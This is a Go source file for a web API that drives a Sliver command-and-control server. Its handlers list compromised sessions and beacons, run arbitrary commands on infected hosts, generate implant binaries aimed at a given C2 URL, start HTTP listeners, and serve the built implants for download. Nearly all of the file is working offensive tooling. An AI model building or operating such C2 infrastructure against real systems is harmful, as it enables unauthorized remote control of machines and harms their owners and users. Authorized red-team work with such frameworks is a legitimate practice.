package server

import (
	"context"
	"errors"
	"fmt"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
	"google.golang.org/protobuf/proto"

	"github.com/syrex1013/ThreatX/sliver"
)

const (
	c2CallTimeout   = 10 * time.Second
	c2BuildTimeout  = 120 * time.Second
	c2BeaconPollMax = 8 * time.Second
	// c2BuildKeep is how many generated artifacts are retained on disk; older
	// implants are pruned after each successful build.
	c2BuildKeep = 20
)

type sliverAgentView struct {
	Kind          string `json:"kind"` // session | beacon
	ID            string `json:"id"`
	Name          string `json:"name"`
	Hostname      string `json:"hostname"`
	Username      string `json:"username,omitempty"`
	OS            string `json:"os,omitempty"`
	Arch          string `json:"arch,omitempty"`
	RemoteAddress string `json:"remote_address,omitempty"`
	ActiveC2      string `json:"active_c2,omitempty"`
	Transport     string `json:"transport,omitempty"`
	Version       string `json:"version,omitempty"`
	LastCheckin   int64  `json:"last_checkin,omitempty"`
	IsDead        bool   `json:"is_dead,omitempty"`
	Interval      int64  `json:"interval,omitempty"`
	Jitter        int64  `json:"jitter,omitempty"`
}

type sliverJobView struct {
	ID          uint32   `json:"id"`
	Name        string   `json:"name"`
	Description string   `json:"description,omitempty"`
	Protocol    string   `json:"protocol,omitempty"`
	Port        uint32   `json:"port,omitempty"`
	Domains     []string `json:"domains,omitempty"`
}

// withSliver dials the Sliver team server described by the operator config and
// runs fn with the live client. The client is always closed.
func (s *Server) withSliver(w http.ResponseWriter, r *http.Request, timeout time.Duration, fn func(ctx context.Context, c *sliver.Client)) {
	cfg, err := sliver.LoadConfig(sliver.ConfigPath())
	if err != nil {
		writeJSON(w, 200, map[string]any{
			"configured": false,
			"connected":  false,
			"error":      "sliver operator config: " + err.Error(),
		})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), timeout)
	defer cancel()
	client, err := sliver.DialConfig(ctx, cfg)
	if err != nil {
		writeJSON(w, 200, map[string]any{
			"configured": true,
			"connected":  false,
			"host":       cfg.LHost,
			"port":       cfg.LPort,
			"error":      err.Error(),
		})
		return
	}
	defer client.Close()
	fn(ctx, client)
}

func (s *Server) c2Status(w http.ResponseWriter, r *http.Request) {
	cfg, err := sliver.LoadConfig(sliver.ConfigPath())
	if err != nil {
		writeJSON(w, 200, map[string]any{
			"configured": false,
			"connected":  false,
			"error":      "sliver operator config: " + err.Error(),
		})
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 5*time.Second)
	defer cancel()
	client, derr := sliver.DialConfig(ctx, cfg)
	if derr != nil {
		writeJSON(w, 200, map[string]any{
			"configured": true, "connected": false,
			"host": cfg.LHost, "port": cfg.LPort, "error": derr.Error(),
		})
		return
	}
	defer client.Close()
	ver, verr := client.Version(ctx)
	if verr != nil {
		writeJSON(w, 200, map[string]any{
			"configured": true, "connected": false,
			"host": cfg.LHost, "port": cfg.LPort, "error": verr.Error(),
		})
		return
	}
	writeJSON(w, 200, map[string]any{
		"configured": true, "connected": true,
		"host": cfg.LHost, "port": cfg.LPort, "version": ver,
	})
}

func (s *Server) c2Beacons(w http.ResponseWriter, r *http.Request) {
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		sessions, serr := c.Sessions(ctx)
		if serr != nil {
			writeJSON(w, 200, map[string]any{"error": "list sessions: " + serr.Error()})
			return
		}
		beacons, berr := c.Beacons(ctx)
		if berr != nil {
			writeJSON(w, 200, map[string]any{"error": "list beacons: " + berr.Error()})
			return
		}
		outSessions := make([]sliverAgentView, 0, len(sessions))
		for _, x := range sessions {
			outSessions = append(outSessions, sliverAgentView{
				Kind: "session", ID: x.GetID(), Name: x.GetName(), Hostname: x.GetHostname(),
				Username: x.GetUsername(), OS: x.GetOS(), Arch: x.GetArch(),
				RemoteAddress: x.GetRemoteAddress(), ActiveC2: x.GetActiveC2(),
				Transport: x.GetTransport(), Version: x.GetVersion(),
				LastCheckin: x.GetLastCheckin(), IsDead: x.GetIsDead(),
			})
		}
		outBeacons := make([]sliverAgentView, 0, len(beacons))
		for _, x := range beacons {
			outBeacons = append(outBeacons, sliverAgentView{
				Kind: "beacon", ID: x.GetID(), Name: x.GetName(), Hostname: x.GetHostname(),
				Username: x.GetUsername(), OS: x.GetOS(), Arch: x.GetArch(),
				RemoteAddress: x.GetRemoteAddress(), ActiveC2: x.GetActiveC2(),
				Transport: x.GetTransport(), Version: x.GetVersion(),
				LastCheckin: x.GetLastCheckin(), IsDead: x.GetIsDead(),
				Interval: x.GetInterval(), Jitter: x.GetJitter(),
			})
		}
		writeJSON(w, 200, map[string]any{"sessions": outSessions, "beacons": outBeacons})
	})
}

func (s *Server) c2Listeners(w http.ResponseWriter, r *http.Request) {
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		jobs, err := c.Jobs(ctx)
		if err != nil {
			writeJSON(w, 200, map[string]any{"error": "list jobs: " + err.Error()})
			return
		}
		out := make([]sliverJobView, 0, len(jobs))
		for _, j := range jobs {
			out = append(out, sliverJobView{
				ID: j.GetID(), Name: j.GetName(), Description: j.GetDescription(),
				Protocol: j.GetProtocol(), Port: j.GetPort(), Domains: j.GetDomains(),
			})
		}
		writeJSON(w, 200, map[string]any{"jobs": out})
	})
}

func (s *Server) c2Task(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Target  string `json:"target"`
		Kind    string `json:"kind"` // session | beacon
		Command string `json:"command"`
		Args    string `json:"args"`
	}
	if err := decode(w, r, &req); err != nil {
		return
	}
	req.Target = strings.TrimSpace(req.Target)
	req.Command = strings.TrimSpace(req.Command)
	if req.Target == "" || req.Command == "" {
		writeErr(w, 400, "target and command are required")
		return
	}
	args := strings.Fields(req.Args)
	kind := strings.ToLower(strings.TrimSpace(req.Kind))
	if kind == "" {
		kind = "session"
	}
	s.withSliver(w, r, c2CallTimeout+c2BeaconPollMax, func(ctx context.Context, c *sliver.Client) {
		execReq := &sliverpb.ExecuteReq{Path: req.Command, Args: args, Output: true}
		if kind == "beacon" {
			execReq.Request = &commonpb.Request{BeaconID: req.Target, Async: true, Timeout: 10}
		} else {
			execReq.Request = &commonpb.Request{SessionID: req.Target}
		}
		resp, err := c.Execute(ctx, execReq)
		if err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		if kind == "beacon" {
			taskID := ""
			if resp.GetResponse() != nil {
				taskID = resp.GetResponse().GetTaskID()
			}
			// Poll briefly so a fast beacon answers within the same call; a slow
			// one stays queued and the UI shows the task id.
			deadline := time.Now().Add(c2BeaconPollMax)
			for taskID != "" && time.Now().Before(deadline) {
				if out, done := beaconTaskOutput(ctx, c, req.Target, taskID); done {
					writeJSON(w, 200, map[string]any{"ok": true, "output": out, "task_id": taskID, "completed": true})
					return
				}
				time.Sleep(500 * time.Millisecond)
			}
			writeJSON(w, 200, map[string]any{"ok": true, "queued": true, "task_id": taskID, "message": "beacon task queued"})
			return
		}
		out := strings.TrimSpace(string(resp.GetStdout()) + "\n" + string(resp.GetStderr()))
		writeJSON(w, 200, map[string]any{"ok": true, "output": out, "completed": true})
	})
}

// beaconTaskOutput checks whether a beacon task finished and returns its
// captured stdout/stderr.
func beaconTaskOutput(ctx context.Context, c *sliver.Client, beaconID, taskID string) (string, bool) {
	tasks, err := c.BeaconTasks(ctx, beaconID)
	if err != nil {
		return "", false
	}
	for _, t := range tasks {
		if t.GetID() != taskID {
			continue
		}
		if len(t.GetResponse()) == 0 {
			return "", false
		}
		var exec sliverpb.Execute
		if uerr := proto.Unmarshal(t.GetResponse(), &exec); uerr != nil {
			return "", false
		}
		return strings.TrimSpace(string(exec.GetStdout()) + "\n" + string(exec.GetStderr())), true
	}
	return "", false
}

func (s *Server) c2Build(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Name     string `json:"name"`
		OS       string `json:"os"`
		Arch     string `json:"arch"`
		Format   string `json:"format"`
		C2URL    string `json:"c2_url"`
		Beacon   *bool  `json:"beacon"`
		Interval int64  `json:"interval"`
		Jitter   int64  `json:"jitter"`
	}
	if err := decode(w, r, &req); err != nil {
		return
	}
	req.Name = strings.TrimSpace(req.Name)
	if req.Name == "" {
		req.Name = "implant"
	}
	if req.OS == "" {
		req.OS = "linux"
	}
	if req.Arch == "" {
		req.Arch = "amd64"
	}
	if req.C2URL == "" {
		writeErr(w, 400, "c2_url is required (e.g. http://sliver:80)")
		return
	}
	beacon := true
	if req.Beacon != nil {
		beacon = *req.Beacon
	}
	cfg, cerr := sliver.ImplantConfigFor(sliver.BuildSpec{
		Name: req.Name, OS: req.OS, Arch: req.Arch, Format: req.Format,
		C2URL: req.C2URL, Beacon: beacon, Interval: req.Interval, Jitter: req.Jitter,
	})
	if cerr != nil {
		writeErr(w, 400, cerr.Error())
		return
	}
	s.withSliver(w, r, c2BuildTimeout, func(ctx context.Context, c *sliver.Client) {
		res, err := c.Generate(ctx, &clientpb.GenerateReq{Config: cfg, Name: req.Name})
		if err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		file := res.GetFile()
		if file == nil || len(file.GetData()) == 0 {
			writeJSON(w, 200, map[string]any{"ok": false, "error": "sliver returned an empty artifact"})
			return
		}
		// Persist the artifact in the task data dir so workers and the operator can
		// download it; only the basename of the sliver-provided name is used.
		dir := filepath.Join(s.m.dir, "c2", "builds")
		if merr := os.MkdirAll(dir, 0o755); merr != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": "artifact dir: " + merr.Error()})
			return
		}
		bname := filepath.Base(file.GetName())
		if bname == "" || bname == "." || bname == "/" {
			bname = req.Name + "-" + req.OS + "-" + req.Arch
		}
		outPath := filepath.Join(dir, bname)
		if werr := os.WriteFile(outPath, file.GetData(), 0o600); werr != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": "write artifact: " + werr.Error()})
			return
		}
		pruneC2Builds(dir, c2BuildKeep)
		writeJSON(w, 200, map[string]any{
			"ok":              true,
			"filename":        bname,
			"size":            len(file.GetData()),
			"path":            outPath,
			"implant_name":    res.GetImplantName(),
			"implant_build":   res.GetImplantBuildID(),
			"beacon":          beacon,
			"os":              req.OS,
			"arch":            req.Arch,
		})
	})
}


func (s *Server) c2StartHTTPListener(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Host   string `json:"host"`
		Port   uint32 `json:"port"`
		Domain string `json:"domain"`
	}
	if err := decode(w, r, &req); err != nil {
		return
	}
	req.Host = strings.TrimSpace(req.Host)
	if req.Host == "" {
		req.Host = "0.0.0.0"
	}
	if req.Port == 0 {
		req.Port = 80
	}
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		job, err := c.StartHTTPListener(ctx, &clientpb.HTTPListenerReq{
			Host: req.Host, Port: req.Port, Domain: strings.TrimSpace(req.Domain),
		})
		if err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		writeJSON(w, 200, map[string]any{"ok": true, "job_id": job.GetJobID(), "type": job.GetType()})
	})
}

func (s *Server) c2KillJob(w http.ResponseWriter, r *http.Request) {
	idStr := r.PathValue("id")
	var id uint32
	for _, c := range idStr {
		if c < '0' || c > '9' {
			writeErr(w, 400, "invalid job id")
			return
		}
		id = id*10 + uint32(c-'0')
	}
	if idStr == "" {
		writeErr(w, 400, "invalid job id")
		return
	}
	s.withSliver(w, r, c2CallTimeout, func(ctx context.Context, c *sliver.Client) {
		if err := c.KillJob(ctx, id); err != nil {
			writeJSON(w, 200, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		writeJSON(w, 200, map[string]any{"ok": true})
	})
}

// c2BuildsDir is where generated implant artifacts live.
func (s *Server) c2BuildsDir() string {
	return filepath.Join(s.m.dir, "c2", "builds")
}

// pruneC2Builds keeps the newest keep regular files in dir and removes the rest.
func pruneC2Builds(dir string, keep int) {
	entries, err := os.ReadDir(dir)
	if err != nil || len(entries) <= keep {
		return
	}
	type f struct {
		name string
		mod  time.Time
	}
	files := make([]f, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		info, ierr := e.Info()
		if ierr != nil {
			continue
		}
		files = append(files, f{name: e.Name(), mod: info.ModTime()})
	}
	if len(files) <= keep {
		return
	}
	sort.Slice(files, func(i, j int) bool { return files[i].mod.After(files[j].mod) })
	for _, old := range files[keep:] {
		_ = os.Remove(filepath.Join(dir, old.name))
	}
}

type c2BuildView struct {
	Name     string `json:"name"`
	Size     int64  `json:"size"`
	Modified string `json:"modified"`
}

func (s *Server) listC2Builds() []c2BuildView {
	entries, err := os.ReadDir(s.c2BuildsDir())
	if err != nil {
		return []c2BuildView{}
	}
	out := make([]c2BuildView, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		info, ierr := e.Info()
		if ierr != nil {
			continue
		}
		out = append(out, c2BuildView{Name: e.Name(), Size: info.Size(), Modified: info.ModTime().UTC().Format(time.RFC3339)})
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Modified > out[j].Modified })
	return out
}

func (s *Server) c2Builds(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]any{"builds": s.listC2Builds(), "retention": c2BuildKeep})
}

// c2BuildSafeName rejects any artifact name that could escape the builds dir.
func c2BuildSafeName(name string) bool {
	if name == "" || name == "." || name == ".." || len(name) > 255 {
		return false
	}
	if strings.ContainsAny(name, "/\\") || strings.Contains(name, "..") {
		return false
	}
	return filepath.Base(name) == name
}

func (s *Server) c2DownloadBuild(w http.ResponseWriter, r *http.Request) {
	name := r.PathValue("name")
	if !c2BuildSafeName(name) {
		writeErr(w, 400, "invalid build name")
		return
	}
	path := filepath.Join(s.c2BuildsDir(), name)
	f, err := os.Open(path)
	if err != nil {
		writeErr(w, 404, "build not found")
		return
	}
	defer f.Close()
	info, err := f.Stat()
	if err != nil || info.IsDir() {
		writeErr(w, 404, "build not found")
		return
	}
	w.Header().Set("Content-Disposition", `attachment; filename="`+strings.ReplaceAll(name, `"`, "")+`"`)
	w.Header().Set("Content-Type", "application/octet-stream")
	http.ServeContent(w, r, name, info.ModTime(), f)
}

// c2Smoke runs a self-contained C2 pipeline check: daemon handshake, spawn a
// throwaway HTTP listener, prove the listener answers, then remove it. It
// never builds or runs an implant, so it is safe to trigger from the UI.
func (s *Server) c2Smoke(w http.ResponseWriter, r *http.Request) {
	type step struct {
		Name   string `json:"name"`
		OK     bool   `json:"ok"`
		Detail string `json:"detail,omitempty"`
	}
	steps := make([]step, 0, 4)
	fail := func(name, detail string) {
		steps = append(steps, step{Name: name, OK: false, Detail: detail})
		writeJSON(w, 200, map[string]any{"ok": false, "steps": steps})
	}
	cfg, err := sliver.LoadConfig(sliver.ConfigPath())
	if err != nil {
		fail("config", err.Error())
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), c2CallTimeout)
	defer cancel()
	client, derr := sliver.DialConfig(ctx, cfg)
	if derr != nil {
		fail("connect", derr.Error())
		return
	}
	defer client.Close()
	ver, verr := client.Version(ctx)
	if verr != nil {
		fail("version", verr.Error())
		return
	}
	steps = append(steps, step{Name: "connect", OK: true, Detail: ver})

	// Prefer a free ephemeral port; Sliver binds the listener on all interfaces.
	port, perr := freeTCPPort()
	if perr != nil {
		fail("listener", perr.Error())
		return
	}
	job, lerr := client.StartHTTPListener(ctx, &clientpb.HTTPListenerReq{Host: "0.0.0.0", Port: uint32(port)})
	if lerr != nil {
		fail("listener", lerr.Error())
		return
	}
	steps = append(steps, step{Name: "listener", OK: true, Detail: fmt.Sprintf("job %d on :%d", job.GetJobID(), port)})
	defer func() {
		kctx, kcancel := context.WithTimeout(context.Background(), c2CallTimeout)
		defer kcancel()
		_ = client.KillJob(kctx, job.GetJobID())
	}()

	// Probe the listener from this container using the sliver service name, the
	// same route an upstream HTTP listener would use.
	host := strings.TrimSpace(os.Getenv("THREATX_C2_SMOKE_HOST"))
	if host == "" {
		host = "sliver"
	}
	probeURL := fmt.Sprintf("http://%s:%d/", host, port)
	req, rerr := http.NewRequestWithContext(ctx, http.MethodGet, probeURL, nil)
	if rerr != nil {
		fail("probe", rerr.Error())
		return
	}
	resp, herr := (&http.Client{Timeout: 4 * time.Second}).Do(req)
	// Any HTTP response proves the listener is alive; Sliver intentionally
	// answers odd paths with a non-200 status.
	if herr != nil {
		fail("probe", herr.Error())
		return
	}
	resp.Body.Close()
	steps = append(steps, step{Name: "probe", OK: true, Detail: fmt.Sprintf("%s → HTTP %d", probeURL, resp.StatusCode)})
	writeJSON(w, 200, map[string]any{"ok": true, "steps": steps})
}

// freeTCPPort asks the kernel for an unused TCP port on 0.0.0.0.
func freeTCPPort() (int, error) {
	ln, err := net.Listen("tcp", "0.0.0.0:0")
	if err != nil {
		return 0, err
	}
	defer ln.Close()
	addr, ok := ln.Addr().(*net.TCPAddr)
	if !ok {
		return 0, errors.New("unexpected listener address")
	}
	return addr.Port, nil
}

// registerC2Routes registers the C2/Sliver endpoints.
func (s *Server) registerC2Routes(mux *http.ServeMux) {
	mux.HandleFunc("GET /api/c2/status", s.c2Status)
	mux.HandleFunc("GET /api/c2/beacons", s.c2Beacons)
	mux.HandleFunc("GET /api/c2/listeners", s.c2Listeners)
	mux.HandleFunc("POST /api/c2/task", s.c2Task)
	mux.HandleFunc("POST /api/c2/build", s.c2Build)
	mux.HandleFunc("POST /api/c2/listener/http", s.c2StartHTTPListener)
	mux.HandleFunc("DELETE /api/c2/jobs/{id}", s.c2KillJob)
	mux.HandleFunc("GET /api/c2/builds", s.c2Builds)
	mux.HandleFunc("GET /api/c2/builds/{name}", s.c2DownloadBuild)
	mux.HandleFunc("POST /api/c2/smoke", s.c2Smoke)
}
